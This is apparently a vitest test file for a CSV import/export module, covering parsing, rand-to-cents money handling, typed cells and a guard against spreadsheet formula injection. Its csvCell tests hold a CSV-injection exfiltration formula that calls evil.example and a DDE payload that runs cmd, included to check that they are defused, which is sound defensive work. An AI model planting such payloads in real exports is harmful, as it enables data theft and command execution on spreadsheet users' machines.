import { describe, expect, it } from "vitest";
import {
  CsvError,
  formatMoneyCell,
  parseBooleanCell,
  parseCsv,
  parseDateCell,
  parseEnumCell,
  parseIntegerCell,
  parseMoneyCell,
  csvCell,
  csvSafeRows,
  serialiseCsv,
} from "./csv";

describe("parseCsv", () => {
  it("reads a simple file", () => {
    const parsed = parseCsv("name,size\nBachelor Gown,L\n");
    expect(parsed.headers).toEqual(["name", "size"]);
    expect(parsed.rows).toEqual([{ name: "Bachelor Gown", size: "L" }]);
  });

  it("handles quoted fields containing commas", () => {
    const parsed = parseCsv('name,notes\n"Gown, Bachelor",fine\n');
    expect(parsed.rows[0]).toEqual({ name: "Gown, Bachelor", notes: "fine" });
  });

  it("handles escaped quotes", () => {
    const parsed = parseCsv('name\n"He said ""hello"""\n');
    expect(parsed.rows[0]?.name).toBe('He said "hello"');
  });

  it("handles a newline inside a quoted field", () => {
    const parsed = parseCsv('name,spec\nGown,"Black gown,\nblue hood"\n');
    expect(parsed.rows[0]?.spec).toBe("Black gown,\nblue hood");
  });

  it("keeps the line number pointing at the line the user sees", () => {
    // A quoted field spanning two lines shifts everything after it. Reporting
    // the row index instead would send someone to the wrong line of a 900-row
    // spreadsheet.
    const parsed = parseCsv('name,spec\nA,"one\ntwo"\nB,three\n');
    expect(parsed.lineNumbers).toEqual([2, 4]);
  });

  it("accepts CRLF line endings, which is what Excel writes", () => {
    const parsed = parseCsv("name,size\r\nGown,L\r\n");
    expect(parsed.rows).toEqual([{ name: "Gown", size: "L" }]);
  });

  it("strips a byte order mark so the first column still matches", () => {
    const parsed = parseCsv("﻿name,size\nGown,L\n");
    expect(parsed.headers[0]).toBe("name");
  });

  it("drops blank lines rather than reporting them as broken rows", () => {
    const parsed = parseCsv("name\nGown\n\n\n");
    expect(parsed.rows).toHaveLength(1);
  });

  it("preserves an empty trailing cell", () => {
    // "800.00," ending in a comma means the last column is empty, which is a
    // null price — not a missing column.
    const parsed = parseCsv("sku,sale_price\nABC,\n");
    expect(parsed.rows[0]).toEqual({ sku: "ABC", sale_price: "" });
  });

  it("rejects a row with the wrong number of columns", () => {
    expect(() => parseCsv("a,b\n1,2,3\n")).toThrow(CsvError);
  });

  it("rejects a duplicated header", () => {
    expect(() => parseCsv("sku,sku\n1,2\n")).toThrow(/appears twice/);
  });

  it("rejects an unterminated quote", () => {
    expect(() => parseCsv('name\n"never closed\n')).toThrow(/Unterminated/);
  });

  it("rejects an empty file", () => {
    expect(() => parseCsv("")).toThrow(/empty/);
  });
});

describe("serialiseCsv", () => {
  it("round-trips values that need quoting", () => {
    const rows = [{ name: 'Gown, "Bachelor"', spec: "one\ntwo" }];
    const parsed = parseCsv(serialiseCsv(["name", "spec"], rows));
    expect(parsed.rows[0]).toEqual(rows[0]);
  });

  it("does not quote what does not need it", () => {
    expect(serialiseCsv(["a", "b"], [{ a: "1", b: "2" }])).toBe("a,b\r\n1,2\r\n");
  });
});

// ---------------------------------------------------------------------------
// The rule the whole feature turns on.
// ---------------------------------------------------------------------------

describe("parseMoneyCell — empty is null, 0 is zero", () => {
  it("reads an empty cell as null, meaning not overridden", () => {
    expect(parseMoneyCell("")).toEqual({ ok: true, value: null });
  });

  it("reads a whitespace-only cell as null", () => {
    expect(parseMoneyCell("   ")).toEqual({ ok: true, value: null });
  });

  it("reads 0 as a real price of zero, not as absent", () => {
    expect(parseMoneyCell("0")).toEqual({ ok: true, value: 0 });
  });

  it("reads 0.00 as a real price of zero", () => {
    expect(parseMoneyCell("0.00")).toEqual({ ok: true, value: 0 });
  });

  it("converts rands to integer cents", () => {
    expect(parseMoneyCell("800.00")).toEqual({ ok: true, value: 80000 });
    expect(parseMoneyCell("250.50")).toEqual({ ok: true, value: 25050 });
  });

  it("accepts what a South African spreadsheet exports", () => {
    expect(parseMoneyCell("R800,00")).toEqual({ ok: true, value: 80000 });
  });

  it("rejects rather than coerces a malformed amount", () => {
    // The failure that matters: reading "eight hundred" as 0 would price a gown
    // at nothing, and nothing would throw.
    const result = parseMoneyCell("eight hundred");
    expect(result.ok).toBe(false);
  });

  it("rejects sub-cent precision instead of rounding it away", () => {
    expect(parseMoneyCell("10.005").ok).toBe(false);
  });

  it("rejects a thousands separator rather than guessing which it is", () => {
    expect(parseMoneyCell("1,234.50").ok).toBe(false);
  });

  it("rejects a negative price", () => {
    expect(parseMoneyCell("-10.00").ok).toBe(false);
  });
});

describe("formatMoneyCell", () => {
  it("is the exact inverse of the parser, so a round trip shows no change", () => {
    for (const cents of [0, 1, 99, 100, 25050, 80000, 123456789]) {
      const formatted = formatMoneyCell(cents);
      expect(parseMoneyCell(formatted)).toEqual({ ok: true, value: cents });
    }
  });

  it("writes null as an empty cell, not as 0.00", () => {
    expect(formatMoneyCell(null)).toBe("");
  });

  it("writes zero as 0.00, not as empty", () => {
    expect(formatMoneyCell(0)).toBe("0.00");
  });

  it("pads the cents", () => {
    expect(formatMoneyCell(80005)).toBe("800.05");
    expect(formatMoneyCell(80050)).toBe("800.50");
  });
});

describe("other cell types", () => {
  it("reads an empty integer as null and a 0 as zero", () => {
    expect(parseIntegerCell("")).toEqual({ ok: true, value: null });
    expect(parseIntegerCell("0")).toEqual({ ok: true, value: 0 });
  });

  it("rejects a decimal where a whole number is wanted", () => {
    expect(parseIntegerCell("3.5").ok).toBe(false);
  });

  it("accepts what spreadsheets emit for a tick box", () => {
    for (const yes of ["TRUE", "true", "Yes", "y", "1"]) {
      expect(parseBooleanCell(yes)).toEqual({ ok: true, value: true });
    }
    for (const no of ["FALSE", "false", "No", "n", "0"]) {
      expect(parseBooleanCell(no)).toEqual({ ok: true, value: false });
    }
  });

  it("reads an empty boolean as null — leave it alone, not set it false", () => {
    expect(parseBooleanCell("")).toEqual({ ok: true, value: null });
  });

  it("rejects a word that is neither true nor false", () => {
    expect(parseBooleanCell("maybe").ok).toBe(false);
  });

  it("matches an enum case-insensitively but returns the canonical value", () => {
    expect(parseEnumCell("Gown", ["gown", "cap"])).toEqual({ ok: true, value: "gown" });
  });

  it("names the allowed values when an enum does not match", () => {
    const result = parseEnumCell("robe", ["gown", "cap"]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.error).toContain("gown, cap");
  });

  it("accepts an ISO date and rejects anything else", () => {
    expect(parseDateCell("2026-09-02")).toEqual({ ok: true, value: "2026-09-02" });
    expect(parseDateCell("02/09/2026").ok).toBe(false);
    expect(parseDateCell("2026-02-30").ok).toBe(false);
  });
});

describe("csvCell", () => {
  it("leaves ordinary text and non-strings alone", () => {
    expect(csvCell("Thabo Mokoena")).toBe("Thabo Mokoena");
    expect(csvCell("Bachelor Gown — Size L")).toBe("Bachelor Gown — Size L");
    expect(csvCell(1250)).toBe(1250);
    expect(csvCell(null)).toBeNull();
  });

  it("defuses every character a spreadsheet reads as a formula", () => {
    for (const start of ["=", "+", "-", "@"]) {
      expect(csvCell(`${start}HYPERLINK("http://x")`)).toBe(`'${start}HYPERLINK("http://x")`);
    }
  });

  it("defuses the classic exfiltration and DDE payloads", () => {
    expect(csvCell('=HYPERLINK("http://evil.example/?d="&A1,"Invoice")')).toMatch(/^'=/);
    expect(csvCell("=cmd|'/c calc'!A1")).toMatch(/^'=/);
  });

  it("is not fooled by leading whitespace", () => {
    // A first-character check that skips whitespace is the usual way this guard
    // is written and the usual way it is bypassed.
    expect(csvCell(" =1+1")).toBe("' =1+1");
    expect(csvCell("\t=1+1")).toBe("'\t=1+1");
    expect(csvCell("\r=1+1")).toBe("'\r=1+1");
  });

  it("preserves the value rather than stripping it", () => {
    // A note starting +27 is a real phone number; the export must still say so.
    const phone = "+27 65 500 8302";
    expect(csvCell(phone)).toBe(`'${phone}`);
    expect(String(csvCell(phone)).slice(1)).toBe(phone);
  });

  it("guards every value of every row", () => {
    const [row] = csvSafeRows([
      { Customer: "=cmd|'/c calc'!A1", Phone: "0821234567", Owed: 25000 },
    ]);
    expect(row!.Customer).toBe("'=cmd|'/c calc'!A1");
    expect(row!.Phone).toBe("0821234567");
    expect(row!.Owed).toBe(25000);
  });

  it("leaves serialiseCsv alone, so the catalogue round-trip is lossless", () => {
    // The catalogue export exists to be edited and imported back. An apostrophe
    // added on the way out would be written into the product name on the way in.
    const name = "-Special Edition Gown";
    const round = parseCsv(serialiseCsv(["name"], [{ name }]));
    expect(round.rows[0]!.name).toBe(name);
  });
});
